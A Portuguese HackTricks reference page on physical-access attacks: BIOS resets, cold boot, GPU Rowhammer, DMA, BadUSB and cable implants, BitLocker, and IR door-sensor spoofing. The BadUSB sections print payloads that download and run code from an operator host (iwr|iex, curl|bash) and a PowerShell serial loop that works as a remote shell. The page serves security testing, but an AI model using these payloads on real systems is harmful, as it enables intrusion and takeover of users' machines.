# <span class="translation-source-anchor" id="physical-attacks"></span>Ataques físicos

{{#include ../banners/hacktricks-training.md}}

Para descobrir interfaces no nível da placa, consoles seriais, acesso à memória flash, canais laterais e técnicas de glitching, consulte [Hacking de hardware](hardware-hacking/README.md) e seus capítulos específicos sobre interfaces. Esta página aborda ataques que exigem acesso físico ao sistema como um todo.

## <span class="translation-source-anchor" id="bios-password-recovery-and-system-security"></span>Recuperação de senhas do BIOS e segurança do sistema

As configurações de firmware de PCs antigos podem ser redefinidas desconectando a bateria CMOS ou usando um jumper de limpeza do CMOS documentado. O tempo necessário com o equipamento desligado depende da placa, e as senhas ou chaves UEFI modernas podem estar armazenadas em memória flash não volátil, em um controlador integrado ou em um dispositivo de segurança e, portanto, permanecer após a remoção da bateria. Consulte o manual da placa ou de serviço antes de fazer um curto entre os pinos; esse procedimento também pode invalidar as medições do TPM e acionar a recuperação da criptografia de disco.

Em sistemas x86 antigos, ferramentas como **killCMOS** e **CmosPwd** podem inspecionar ou alterar configurações armazenadas no CMOS em um ambiente inicializável. O CmosPwd reconhece formatos de senha de um conjunto documentado de famílias de BIOS antigas e pode fazer backup, restaurar ou apagar/eliminar o estado do CMOS; suas versões publicadas destinam-se a ambientes DOS/Windows antigos, Linux, FreeBSD, e NetBSD.<sup>[[18]](#references)</sup> Esses utilitários não são ferramentas genéricas para remover senhas UEFI e exigem acesso suficiente ao hardware/firmware.

Alguns firmwares de laptop exibem um código de desafio específico do fabricante após várias tentativas malsucedidas de senha. Bancos de dados como [bios-pw.org](https://bios-pw.org) podem derivar senhas de recuperação antigas do fabricante para alguns modelos, mas muitos sistemas implementam um bloqueio sem um desafio que possa ser usado para derivar a senha. Considere qualquer senha gerada específica do modelo e evite esgotar os contadores permanentes de tentativas.

### <span class="translation-source-anchor" id="uefi-security"></span>Segurança UEFI

Em sistemas **UEFI** modernos, o CHIPSEC pode auditar as proteções das variáveis do Secure Boot. Comece pela verificação não modificadora abaixo; o modo opcional `-a modify` tenta corromper as variáveis deliberadamente e só deve ser usado em um sistema de laboratório recuperável. O próprio CHIPSEC alerta que seu driver privilegiado e o acesso de baixo nível ao hardware são inadequados para endpoints de produção.<sup>[[11]](#references)</sup>

```bash
chipsec_main -m common.secureboot.variables
# Destructive validation on a recoverable test system only:
chipsec_main -m common.secureboot.variables -a modify
```

---

## <span class="translation-source-anchor" id="ram-analysis-and-cold-boot-attacks"></span>Análise de RAM e ataques de cold boot

A DRAM não perde imediatamente todos os bits quando a atualização para. A taxa de decaimento varia bastante conforme a tecnologia do módulo e a temperatura; o resfriamento pode preservar dados úteis por muito mais tempo do que um ciclo de energia sem resfriamento. Um ataque de cold boot reinicializa rapidamente o sistema em um pequeno ambiente de aquisição ou transfere um módulo resfriado, captura a memória bruta e reconstrói chaves criptográficas apesar do decaimento dos bits. Um utilitário de cópia de disco não é automaticamente uma ferramenta de captura de memória física, e o Volatility analisa uma captura em vez de adquiri-la; use uma ferramenta de aquisição validada e adequada à plataforma.<sup>[[12]](#references)</sup>

---

## <span class="translation-source-anchor" id="gpu-rowhammer-against-page-tables"></span>Rowhammer em GPU contra tabelas de páginas

Os ataques modernos de Rowhammer em GPU tornam-se muito mais eficazes quando têm como alvo os **metadados da memória virtual da GPU** , em vez de buffers comuns. Trabalhos recentes sobre **GPUs NVIDIA Ampere com GDDR6** mostram que um invasor que execute código CUDA sem privilégios pode criar padrões de hammering específicos para GPU, usar o **posicionamento de dados na memória** para colocar estruturas de paginação em linhas vulneráveis, e então inverter bits na **tabela de páginas de último nível** ou em um **diretório de páginas** intermediário. Depois que uma única entrada de tradução é corrompida, o invasor pode estabelecer **leitura/gravação arbitrária da memória da GPU** e, em seguida, avançar para comprometer o host.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="exploitation-pattern"></span>Padrão de exploração

1. **Identificar linhas vulneráveis a hammering** na GDDR6 e criar padrões de hammering cientes de atualizações e não uniformes que contornem as mitigações na DRAM.
2. **Manipular as alocações da GPU** para que o driver coloque estruturas de tradução de páginas em locais físicos vulneráveis a hammering, em vez de mantê-las no pool protegido padrão. Na prática, isso pode significar esgotar a região de baixa memória das tabelas de páginas e pulverizar grandes mapeamentos UVM esparsos com passos controlados.
3. **Alterar metadados de tradução** , como **PFN** ou bits relacionados à janela de endereçamento, dentro de uma entrada de tabela de páginas/diretório de páginas, para que a página virtual controlada pelo invasor seja resolvida como páginas de tabelas de páginas, memória arbitrária da GPU ou mapeamentos do sistema visíveis ao host.
4. Reutilizar o mapeamento falsificado para reescrever entradas adicionais de tradução e escalar para **leitura/gravação arbitrária da memória da GPU** em diferentes contextos da GPU.

### <span class="translation-source-anchor" id="host-pivot-and-mitigations"></span>Avanço para o host e mitigações

- Com o **IOMMU desativado**, mapeamentos falsificados da janela de endereçamento do sistema podem expor **memória física do host** arbitrária à GPU, transformando a primitiva da GPU em comprometimento total do host.<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>
- O **GDDRHammer** tem como alvo entradas de tabela de páginas de último nível, enquanto o **GeForge** demonstra que corromper um nível do diretório de páginas pode ser mais fácil, pois a inversão de um bit pode redirecionar uma subárvore de tradução maior. Não considere apenas uma camada de paginação crítica para a segurança.<sup>[[1]](#references)[[2]](#references)</sup>
- O **IOMMU** continua sendo importante porque bloqueia o caminho direto para acesso arbitrário à memória do host usado pelo GDDRHammer/GeForge, mas **não é uma mitigação completa**. O **GPUBreach** demonstra um segundo estágio de avanço, no qual o invasor corrompe buffers da CPU graváveis pela GPU e de propriedade do driver, e então aciona falhas de segurança de memória no driver da NVIDIA para obter uma primitiva de gravação no kernel e um **shell de root** , mesmo com o IOMMU ativado.<sup>[[3]](#references)</sup>
- A **ECC em nível de sistema** é uma medida prática de reforço da segurança em GPUs compatíveis para estações de trabalho/servidores. GPUs de consumo sem ECC oferecem uma defesa mais fraca.<sup>[[4]](#references)</sup>
- Esses ataques não são puramente teóricos: o **GeForge** relatou **1.171** inversões de bits em uma RTX 3060 e **202** em uma RTX A6000, o suficiente para montar uma cadeia funcional de escalonamento de privilégios no host.<sup>[[2]](#references)[[9]](#references)</sup>

---

## <span class="translation-source-anchor" id="direct-memory-access-dma-attacks"></span>Ataques de acesso direto à memória (DMA)

Para obter informações sobre a aplicação de patches offline de UEFI IFR/NVRAM que podem rebaixar a imposição do IOMMU no pré-boot e viabilizar uma cadeia de ataque DMA no Windows, consulte:

{{#ref}}
firmware-analysis/uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

O **Inception** demonstra **aquisição e aplicação de patches na memória por DMA** por meio de interfaces como FireWire e configurações antigas de Thunderbolt, incluindo assinaturas históricas de desvio de login. Não é simplesmente “ineficaz contra o Windows 10”: a possibilidade de exploração depende da interface, da compilação do sistema-alvo, da política do IOMMU, do estado de bloqueio e de o recurso Proteção contra DMA do Kernel do Windows ser compatível e estar ativado. O Windows 10 versão 1803 e posteriores introduziram a Proteção contra DMA do Kernel em plataformas compatíveis, alterando substancialmente a superfície de ataque.<sup>[[13]](#references)[[14]](#references)</sup>

---

## <span class="translation-source-anchor" id="live-cdusb-for-system-access"></span>Live CD/USB para acesso ao sistema

Em um volume do Windows sem criptografia ou já desbloqueado, um ambiente offline pode substituir binários de acessibilidade, como **sethc.exe** ou **Utilman.exe** , por **cmd.exe**, disponibilizando um prompt de comando do SYSTEM quando o atalho correspondente da tela de logon é acionado. Ferramentas como **chntpw** podem editar dados de contas locais do SAM. Esses métodos não contornam um volume do BitLocker bloqueado e podem danificar credenciais protegidas por DPAPI/EFS; preserve cópias forenses e backups.

O **Kon-Boot** é uma ferramenta comercial de desvio da autenticação durante a inicialização, para configurações compatíveis de Windows/macOS. A compatibilidade depende do sistema operacional, do modo do firmware, do Secure Boot e da configuração de criptografia do disco; a ferramenta não descriptografa um volume bloqueado pelo BitLocker.<sup>[[10]](#references)</sup>

---

## <span class="translation-source-anchor" id="handling-windows-security-features"></span>Como lidar com os recursos de segurança do Windows

### <span class="translation-source-anchor" id="boot-and-recovery-shortcuts"></span>Atalhos de inicialização e recuperação

- **Delete/Supr**, F2, F10 ou outra tecla do fabricante pode abrir a configuração do firmware.
- **F8** abre as opções avançadas de inicialização legadas do Windows apenas em configurações nas quais esse caminho continua habilitado; o acesso à recuperação atual varia.
- Manter **Shift** pressionada pode impedir o logon automático do Windows em algumas configurações, embora as definições de política/registro possam desativar esse comportamento.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="bad-usb-devices"></span>Dispositivos USB maliciosos

Dispositivos como o **USB Rubber Ducky** e placas Teensy podem ser reconhecidos como teclados HID confiáveis e injetar sequências de teclas predefinidas. A carga útil inicialmente tem os privilégios e o acesso à área de trabalho da sessão conectada; solicitações do UAC, bloqueio de tela, layout do teclado, tempo e políticas USB de endpoint ainda impõem restrições.<sup>[[15]](#references)</sup>

Periféricos programáveis também podem atacar analisadores do kernel do host e coordenar vários dispositivos USB para preparar o heap e divulgar informações:

{{#ref}}
../binary-exploitation/linux-kernel-exploitation/usb-audio-descriptor-oob-kaslr-leak.md
{{#endref}}

Consulte este caso envolvendo um analisador de armazenamento em massa UAS do Windows:

{{#ref}}
../binary-exploitation/windows-kernel-exploitation/uasp-report-luns-cache-size-oob-write.md
{{#endref}}

### <span class="translation-source-anchor" id="volume-shadow-copy"></span>Cópia de Sombra de Volume

Privilégios de administrador ou de backup podem criar uma cópia de sombra ou salvar hives do Registro para obter arquivos bloqueados, como **SAM** e **SYSTEM** . Essa é uma técnica de coleta pós-comprometimento, não uma forma de contornar privilégios, e deve ser correlacionada com eventos de `diskshadow`/VSS e exportação de hives do Registro.

## <span class="translation-source-anchor" id="badusb--hid-implant-techniques"></span>Técnicas de implante BadUSB / HID

### <span class="translation-source-anchor" id="nfc-triggered-android-hid-gadget"></span>Dispositivo HID Android acionado por NFC

Um celular Android com root pode se tornar um teclado USB programável somente quando o controlador USB e o kernel oferecem **suporte a USB gadget/HID**. Em dispositivos compatíveis, o Kali NetHunter disponibiliza perfis de gadget por meio do **USB Arsenal**. Outra opção é o [USB Gadget Tool](https://github.com/tejado/android-usb-gadget), que cria funções de gadget ConfigFS e pode disponibilizar dispositivos de caracteres de teclado/mouse, como `/dev/hidg0` e `/dev/hidg1`. A ferramenta apenas cria o endpoint do gadget; um processo separado precisa gravar relatórios HID nele. O acesso root não compensa a ausência de ConfigFS, suporte a gadget HID ou de um controlador USB de dispositivo funcional no kernel.<sup>[[19]](#references)[[20]](#references)[[21]](#references)</sup>

Esse endpoint pode ser combinado com NFC Android como acionador físico. O aplicativo [NFC-to-HID](https://github.com/androidmalware/NFC-to-HID) lê o UID de uma etiqueta, converte-o para a representação esperada, verifica uma lista de permissões local e, quando encontra uma correspondência, envia uma sequência de teclado configurada no estilo Rubber Ducky. O host conectado recebe uma entrada de teclado comum e não precisa de software NFC.<sup>[[22]](#references)[[24]](#references)</sup>

Valide o reconhecimento e o layout do teclado em um editor de texto vazio antes de usar atalhos ou comandos. Uma carga útil inofensiva é:<sup>[[24]](#references)</sup>

```text
DELAY 1000
STRING NFC HID test successful
ENTER
```

Limites de confiança importantes:<sup>[[22]](#references)[[23]](#references)[[24]](#references)</sup>

- Uma **lista de permissões de UID é identificação, não autenticação**. Os UIDs são públicos, e alguns tipos de tokens ou emuladores permitem clonagem ou falsificação. Um UID permitido copiado segue o mesmo fluxo de execução do token original.
- O módulo Magisk **NfcScreenOff** corrige o serviço NFC para que ele se comporte como se a tela estivesse ligada e desbloqueada. Se o telefone já estiver conectado a um host, isso pode permitir que alguém acione a carga útil sem desbloquear o telefone.
- Senhas, tokens de API e comandos armazenados no payload são segredos recuperáveis em um dispositivo com root ou com o bootloader desbloqueado. Digitar uma senha por HID é uma automação de senhas reutilizáveis, não uma autenticação sem senha.
- A injeção HID atua com os privilégios da área de trabalho ativa e depende do foco, do tempo e do layout do teclado do host. Exija confirmação recente do usuário antes de executar ações sensíveis, evite incluir segredos privilegiados em scripts e use um autenticador de desafio-resposta criptográfico para autenticação real.

### <span class="translation-source-anchor" id="wi-fi-managed-cable-implants"></span>Implantes em cabos gerenciados por Wi-Fi

- Implantes baseados em ESP32-S3, como o **Evil Crow Cable Wind** , ficam ocultos em cabos USB-A→USB-C ou USB-C↔USB-C, são enumerados exclusivamente como um teclado USB e expõem sua pilha C2 por Wi-Fi. O operador só precisa alimentar o cabo a partir do host da vítima, criar um ponto de acesso chamado `Evil Crow Cable Wind` com a senha `123456789`, e acessar [http://cable-wind.local/](http://cable-wind.local/) (ou seu endereço DHCP) para chegar à interface HTTP incorporada.<sup>[[8]](#references)</sup>
- A interface do navegador oferece abas para *Editor de payload*, *Enviar payload*, *Listar payloads*, *Execução automática*, *Shell remoto* e *Configuração*. Os payloads armazenados são identificados por sistema operacional, os layouts de teclado são alternados em tempo real e as strings VID/PID podem ser alteradas para imitar periféricos conhecidos.
- Como o C2 fica dentro do cabo, um telefone pode preparar payloads, acionar a execução e gerenciar as credenciais de Wi-Fi sem usar a rede da organização — algo útil em intrusões físicas de curta duração.

### <span class="translation-source-anchor" id="os-aware-autoexec-payloads"></span>Payloads AutoExec com reconhecimento do sistema operacional

- As regras do AutoExec associam um ou mais payloads para serem executados imediatamente após a enumeração USB. O implante realiza uma identificação leve do sistema operacional e seleciona o script correspondente.
- Fluxo de trabalho de exemplo:
  - *Windows:* `GUI r` → `powershell.exe` → `STRING powershell -nop -w hidden -c "iwr http://10.0.0.1/drop.ps1|iex"` → `ENTER`.
  - *macOS/Linux:* `COMMAND SPACE` (Spotlight) ou `CTRL ALT T` (terminal) → `STRING curl -fsSL http://10.0.0.1/init.sh | bash` → `ENTER`.
- Como a execução não requer supervisão, basta trocar um cabo de carregamento para obter acesso inicial do tipo “conectar e comprometer”, no contexto do usuário conectado.

### <span class="translation-source-anchor" id="hid-bootstrapped-remote-shell-over-wi-fi-tcp"></span>Shell remoto iniciado por HID via TCP sobre Wi-Fi

1. **Inicialização por pressionamento de teclas:** Um payload armazenado abre um console e cola um loop que executa tudo o que chega pelo novo dispositivo serial USB. Uma variante mínima para Windows é:

```powershell
$port=New-Object System.IO.Ports.SerialPort 'COM6',115200,'None',8,'One'
$port.Open(); while($true){$cmd=$port.ReadLine(); if($cmd){Invoke-Expression $cmd}}
```

2. **Ponte do cabo:** O implante mantém aberto o canal USB CDC enquanto seu ESP32-S3 inicia um cliente TCP (script Python, APK Android ou executável para desktop) que se conecta de volta ao operador. Todos os bytes digitados na sessão TCP são encaminhados para o loop serial acima, permitindo a execução remota de comandos até mesmo em hosts isolados da rede. A saída é limitada, por isso os operadores normalmente executam comandos às cegas (criação de contas, preparação de ferramentas adicionais etc.).

### <span class="translation-source-anchor" id="http-ota-update-surface"></span>Superfície de atualização OTA por HTTP

- A interface documentada do Evil Crow Cable Wind expõe um endpoint de atualização de firmware sem autenticação em `/update`:<sup>[[8]](#references)</sup>

```bash
curl -F "file=@firmware.ino.bin" http://cable-wind.local/update
```

- Operadores em campo podem trocar recursos em funcionamento (por exemplo, instalar o firmware USB Army Knife) durante o engajamento, sem abrir o cabo, permitindo que o implante passe a novas funcionalidades enquanto permanece conectado ao host-alvo.

## <span class="translation-source-anchor" id="bypassing-bitlocker-encryption"></span>Contornando a criptografia do BitLocker

Uma aquisição forense autorizada de um sistema ativo ou que esteve em funcionamento recentemente pode conter uma chave mestra de volume do BitLocker ou material de chave relacionado enquanto o volume está desbloqueado. Ferramentas comerciais como Elcomsoft Forensic Disk Decryptor e Passware Kit Forensic podem pesquisar imagens de memória compatíveis, arquivos de hibernação ou despejos de memória, mas o sucesso não é garantido. O Windows moderno também criptografa despejos de memória quando o BitLocker está habilitado, e uma senha de recuperação armazenada de 48 dígitos é um artefato diferente de uma chave de volume em memória.<sup>[[12]](#references)[[16]](#references)</sup>

---

## <span class="translation-source-anchor" id="social-engineering-for-recovery-key-addition"></span>Engenharia social para adicionar uma chave de recuperação

Um invasor que convença um administrador a executar comandos de gerenciamento do BitLocker pode adicionar um protetor por senha de recuperação, chave externa ou outro tipo e, em seguida, capturá-lo. Uma senha de recuperação não pode ser uma sequência arbitrária de zeros: as senhas numéricas de recuperação do BitLocker têm um formato validado de 48 dígitos. A sintaxe pertinente para administração autorizada é `manage-bde -protectors -add C: -recoverypassword`; liste os protetores resultantes com `manage-bde -protectors -get C:`. Monitore a adição de protetores e garanta que o novo material de recuperação seja armazenado em custódia apenas em locais aprovados.<sup>[[16]](#references)</sup>

---

## <span class="translation-source-anchor" id="exploiting-chassis-intrusion--maintenance-switches-to-factory-reset-the-bios"></span>Explorando interruptores de intrusão no chassi/manutenção para restaurar o BIOS às configurações de fábrica

Muitos laptops modernos e desktops compactos incluem um **interruptor de intrusão no chassi** monitorado pelo controlador incorporado (EC) e pelo firmware do BIOS/UEFI.  Embora a finalidade principal do interruptor seja emitir um alerta quando um dispositivo é aberto, às vezes os fabricantes implementam um **atalho de recuperação não documentado** , acionado quando o interruptor é alternado em um padrão específico.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="how-the-attack-works"></span>Como o ataque funciona

1. O interruptor é conectado a uma **interrupção GPIO** no EC.
2. O firmware em execução no EC acompanha o **momento e o número de acionamentos**.
3. Quando um padrão codificado é reconhecido, o EC invoca uma rotina de *redefinição da placa-mãe* que **apaga o conteúdo da NVRAM/CMOS do sistema**.
4. Na próxima inicialização, os modelos afetados carregam o estado de firmware redefinido. Dependendo do fabricante e da revisão, o estado apagado pode incluir uma senha de supervisor, configurações de inicialização personalizadas ou chaves do Secure Boot cadastradas; o estado do TPM e os efeitos sobre a criptografia do disco devem ser avaliados separadamente.

> Uma redefinição do firmware pode restaurar as opções de inicialização externa, mas **não** descriptografa o armazenamento. O BitLocker ou outro sistema de criptografia de disco completo pode entrar em modo de recuperação após alterações no TPM/firmware e ainda proteger a unidade interna sem uma chave de recuperação.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="real-world-example--framework-13-laptop"></span>Exemplo do mundo real – laptop Framework 13

O atalho de recuperação do Framework 13 (11ª/12ª/13ª geração) é:

```text
Press intrusion switch  →  hold 2 s
Release                 →  wait 2 s
(repeat the press/release cycle 10× while the machine is powered)
```

Após o décimo ciclo, o EC define um sinalizador que instrui o BIOS a apagar a NVRAM na próxima reinicialização.  Todo o procedimento leva cerca de 40 s e requer **nada além de uma chave de fenda**.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="generic-exploitation-procedure"></span>Procedimento genérico de exploração

1. Ligue o alvo ou suspenda-o e retome-o para que o EC esteja em execução.
2. Remova a tampa inferior para expor o interruptor de intrusão/manutenção.
3. Reproduza o padrão de alternância específico do fabricante (consulte a documentação e os fóruns ou faça engenharia reversa do firmware do EC).
4. Remonte e reinicie; em seguida, verifique quais configurações de firmware e credenciais realmente foram alteradas.
5. Se houver autorização e a inicialização por dispositivo externo estiver disponível, inicialize uma imagem live controlada. Quando um volume interno for legitimamente desbloqueado (ou se nunca tiver sido criptografado), o ambiente live poderá obter credenciais e dados ou inspecionar a partição do sistema EFI. Modificar essa partição para instalar um implante EFI é uma ação persistente e altamente intrusiva, além de continuar sujeita às limitações do Secure Boot, da inicialização medida, da proteção contra gravação do firmware e do monitoramento de endpoints. O armazenamento criptografado continua inacessível sem a chave ou o material de recuperação.

### <span class="translation-source-anchor" id="detection--mitigation"></span>Detecção e mitigação

* Registre os eventos de intrusão no chassi no console de gerenciamento do sistema operacional e correlacione-os com reinicializações inesperadas do BIOS.
* Use **selos que evidenciam violação** nos parafusos e nas tampas para detectar aberturas.
* Mantenha os dispositivos em **áreas com acesso físico controlado**; presuma que o acesso físico equivale ao comprometimento total.
* Quando disponível, desative o recurso “maintenance switch reset” do fabricante ou exija uma autorização criptográfica adicional para reinicializações da NVRAM.

---

## <span class="translation-source-anchor" id="covert-ir-injection-against-no-touch-exit-sensors"></span>Injeção encoberta de infravermelho contra sensores de saída sem contato

### <span class="translation-source-anchor" id="sensor-characteristics"></span>Características do sensor
- Sensores comuns de “saída com gesto” combinam um emissor de LED de infravermelho próximo com um módulo receptor semelhante ao de um controle remoto de TV, que só sinaliza nível lógico alto depois de detectar vários pulsos (~4–10) na portadora correta (≈30 kHz).<sup>[[7]](#references)</sup>
- Uma cobertura plástica impede que o emissor e o receptor se vejam diretamente, levando o controlador a presumir que qualquer portadora validada veio de uma reflexão próxima e a acionar um relé que abre a fechadura da porta.
- Quando o controlador detecta um alvo, muitas vezes altera o envelope de modulação de saída, mas o receptor continua aceitando qualquer rajada que corresponda à portadora filtrada.

### <span class="translation-source-anchor" id="attack-workflow"></span>Fluxo de ataque
1. **Capture o perfil de emissão** – conecte um analisador lógico aos pinos do controlador para registrar as formas de onda anteriores e posteriores à detecção que acionam o LED infravermelho interno.
2. **Reproduza apenas a forma de onda “pós-detecção”** – remova ou ignore o emissor original e acione um LED infravermelho externo com o padrão já disparado, desde o início. Como o receptor só se importa com a contagem e a frequência dos pulsos, ele interpreta a portadora falsificada como uma reflexão genuína e ativa a linha do relé.
3. **Controle a transmissão** – transmita a portadora em rajadas ajustadas (por exemplo, dezenas de milissegundos ligada e um período semelhante desligada) para fornecer a contagem mínima de pulsos sem saturar o AGC do receptor nem a lógica de tratamento de interferência. A emissão contínua dessensibiliza rapidamente o sensor e impede o acionamento do relé.

### <span class="translation-source-anchor" id="long-range-reflective-injection"></span>Injeção refletiva de longo alcance
- Substituir o LED de bancada por um diodo infravermelho de alta potência, um driver MOSFET e óptica de focalização permite acionar o sensor de forma confiável a ~6 m de distância.
- O atacante não precisa ter linha de visão para a abertura do receptor; direcionar o feixe para paredes internas, estantes ou batentes de portas visíveis através do vidro permite que a energia refletida entre no campo de visão de ~30° e simule um gesto com a mão a curta distância.
- Como os receptores esperam apenas reflexões fracas, um feixe externo muito mais forte pode ricochetear em várias superfícies e ainda assim permanecer acima do limiar de detecção.

### <span class="translation-source-anchor" id="weaponised-attack-torch"></span>Lanterna de ataque armada
- Incorporar o driver a uma lanterna comercial disfarça a ferramenta, deixando-a à vista. Substitua o LED visível por um LED IR de alta potência compatível com a banda do receptor, adicione um ATtiny412 (ou similar) para gerar rajadas de ≈30 kHz e use um MOSFET para drenar a corrente do LED.
- Uma lente telescópica de zoom concentra o feixe para aumentar o alcance e a precisão, enquanto um motor de vibração controlado por MCU fornece confirmação tátil de que a modulação está ativa, sem emitir luz visível.
- Alternar entre vários padrões de modulação armazenados (com frequências portadoras e envelopes ligeiramente diferentes) aumenta a compatibilidade entre famílias de sensores rebatizados, permitindo que o operador varra superfícies refletoras até o relé clicar audivelmente e a porta destrancar.

---

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [GDDRHammer: Perturbando intensamente linhas DRAM — ataques Rowhammer entre componentes em GPUs modernas](https://gddr.fail/files/gddrhammer.pdf)
- [2] [GeForge: martelando a memória GDDR para forjar tabelas de páginas de GPU por diversão e lucro](https://stefan1wan.github.io/files/GeForge.pdf)
- [3] [GPUBreach: ataques de escalonamento de privilégios em GPUs usando Rowhammer](https://gururaj-s.github.io/assets/pdf/SP26_GPUBreach.pdf)
- [4] [NVIDIA - Aviso de segurança: Rowhammer - julho de 2025](https://nvidia.custhelp.com/app/answers/detail/a_id/5671/~/security-notice%3A-rowhammer---july-2025)
- [5] [Pentest Partners – “Framework 13. Pressione aqui para pwnar”](https://www.pentestpartners.com/security-blog/framework-13-press-here-to-pwn/)
- [6] [FrameWiki – Guia de reinicialização da placa-mãe](https://framewiki.net/guides/mainboard-reset)
- [7] [SensePost – “Noooooooo Touch! – Contornando sensores infravermelhos de saída sem toque com uma lanterna IR disfarçada”](https://sensepost.com/blog/2025/noooooooooo-touch/)
- [8] [Mobile-Hacker – “Conecte, use, pwn: invadindo com o cabo Evil Crow Cable Wind”](https://www.mobile-hacker.com/2025/12/01/plug-play-pwn-hacking-with-evil-crow-cable-wind/)
- [9] [Bruce Schneier - Ataque Rowhammer contra chips NVIDIA](https://www.schneier.com/blog/archives/2026/05/rowhammer-attack-against-nvidia-chips.html)
- [10] [Documentação oficial do Kon-Boot e informações de compatibilidade](https://kon-boot.com/)
- [11] [Documentação do CHIPSEC - proteções de variáveis do Secure Boot](https://chipsec.github.io/modules/chipsec.modules.common.secureboot.variables.html)
- [12] [Lest We Remember: ataques de cold boot a chaves de criptografia](https://www.usenix.org/legacy/events/sec08/tech/full_papers/halderman/halderman.pdf)
- [13] [Inception - manipulação de memória física por DMA](https://github.com/carmaa/inception)
- [14] [Microsoft Learn - Proteção contra DMA do kernel](https://learn.microsoft.com/en-us/windows/security/hardware-security/kernel-dma-protection-for-thunderbolt)
- [15] [Documentação do Hak5 USB Rubber Ducky](https://docs.hak5.org/hak5-usb-rubber-ducky/)
- [16] [Microsoft Learn - Guia de operações do BitLocker](https://learn.microsoft.com/en-us/windows/security/operating-system-security/data-protection/bitlocker/operations-guide)
- [17] [Microsoft Learn - comportamento de manter Shift pressionada e do logon automático](https://learn.microsoft.com/en-us/troubleshoot/windows-client/user-profiles-and-logon/hold-shift-key-shutting-down-not-disable-automatic-logon)
- [18] [CGSecurity - Documentação e downloads do CmosPwd](https://www.cgsecurity.org/wiki/CmosPwd)
- [19] [Documentação do Kali Linux - NetHunter USB-Arsenal](https://www.kali.org/docs/nethunter/nethunter-usbarsenal/)
- [20] [Documentação do kernel Linux - driver de gadget USB HID](https://docs.kernel.org/usb/gadget_hid.html)
- [21] [Ferramenta USB Gadget](https://github.com/tejado/android-usb-gadget)
- [22] [NFC para HID](https://github.com/androidmalware/NFC-to-HID)
- [23] [NfcScreenOff](https://github.com/Jon8RFC/NfcScreenOff)
- [24] [Transforme um celular Android com root em um autenticador NFC e uma ferramenta de automação para seu PC](https://mobile-hacker.com/2026/09/21/turn-a-rooted-android-phone-into-an-nfc-authenticator-and-automation-tool-for-your-pc/)

{{#include ../banners/hacktricks-training.md}}
